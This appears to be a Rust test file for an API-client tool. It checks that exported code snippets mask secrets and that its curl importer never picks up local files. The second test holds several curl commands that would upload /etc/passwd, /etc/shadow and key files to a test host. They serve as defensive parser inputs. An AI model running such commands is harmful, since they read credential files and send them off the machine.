use super::*;

#[tokio::test]
async fn copies_as_code() {
    let deck = deck().await;
    let mut shop = deck.api.collections().await.unwrap().remove(0);
    shop.variables = vec![
        var("base", "https://shop.test"),
        secret_var("key", "k-secret"),
    ];
    shop.auth = bearer("t-secret");
    deck.api.collection_save(shop).await.unwrap();
    let mut request = deck.new_request("Create", "{{base}}/items/{{missing}}");
    request.method = "POST".into();
    request.query = vec![param("k", "{{key}}")];
    request.body.mode = ApiBodyMode::UrlEncoded;
    request.body.url_encoded = vec![param("a b", "1&2")];
    let request = deck.save(request).await;
    let mut call = ApiCall {
        request,
        environment_id: None,
        host_id: None,
    };

    let targets = deck.api.code_targets();
    assert!(targets.len() > 15);
    for target in &targets {
        let hidden = deck.api.code(&call, &target.id, false).await.unwrap();
        // The escape character of cmd.
        let hidden = hidden.replace('^', "");
        assert!(!hidden.contains("secret"), "{}: {hidden}", target.id);
        assert!(hidden.contains("***"), "{}: {hidden}", target.id);
        assert!(hidden.contains("missing}}"), "{}: {hidden}", target.id);
        let open = deck.api.code(&call, &target.id, true).await.unwrap();
        let open = open.replace('^', "");
        assert!(open.contains("t-secret") && open.contains("k-secret"));
        assert!(
            open.contains("shop.test") && open.contains("/items/"),
            "{open}"
        );
    }
    let curl = deck.api.code(&call, "curl", true).await.unwrap();
    let back = deck.api.parse_curl(&curl).await.unwrap().unwrap();
    assert_eq!(back.method, "POST");
    assert_eq!(back.body.url_encoded[0].key, "a b");
    assert_eq!(back.body.url_encoded[0].value, "1&2");
    assert!(deck.api.parse_curl("hello").await.unwrap().is_none());

    call.request.auth = auth(
        ApiAuthKind::Basic,
        &[("username", "ana"), ("password", "p-secret")],
    );
    let hidden = deck.api.code(&call, "curl", false).await.unwrap();
    assert!(hidden.contains("Basic ***"), "{hidden}");
    call.request.auth = auth(
        ApiAuthKind::ApiKey,
        &[("key", "api"), ("value", "x y"), ("in", "query")],
    );
    let open = deck.api.code(&call, "curl", true).await.unwrap();
    assert!(open.contains("&api=x%20y"), "{open}");
    call.request.auth = auth(ApiAuthKind::Digest, &[("username", "ana")]);
    let error = deck.api.code(&call, "curl", true).await.unwrap_err();
    assert_eq!(error.code, ErrorCode::Unsupported);
    call.request.auth = ApiAuth::default();
    assert!(deck.api.code(&call, "cobol", true).await.is_err());
}

#[tokio::test]
async fn a_pasted_command_never_chooses_a_file() {
    let deck = deck().await;
    let text =
        "curl https://x.test -F 'a=@/etc/passwd' -F 'b=</etc/shadow' --cert /c.pem --key /k.pem";
    let form = deck.api.parse_curl(text).await.unwrap().unwrap();
    assert_eq!(form.body.mode, ApiBodyMode::FormData);
    for text in [
        "curl https://x.test -d @/etc/passwd",
        "curl https://x.test --data-binary @/etc/passwd",
        "curl https://x.test --data-urlencode a@/etc/passwd",
        "curl https://x.test -T /etc/passwd",
        "curl https://x.test --json @/etc/passwd -b /etc/passwd",
        "curl https://x.test -K /etc/passwd -H @/etc/passwd",
    ] {
        let parsed = deck.api.parse_curl(text).await;
        let Ok(parsed) = parsed else { continue };
        let all = serde_json::to_string(&parsed).unwrap();
        assert!(!all.contains("passwd"), "{text}: {all}");
    }
    let all = serde_json::to_string(&form).unwrap();
    for path in ["passwd", "shadow", ".pem"] {
        assert!(!all.contains(path), "{all}");
    }
}
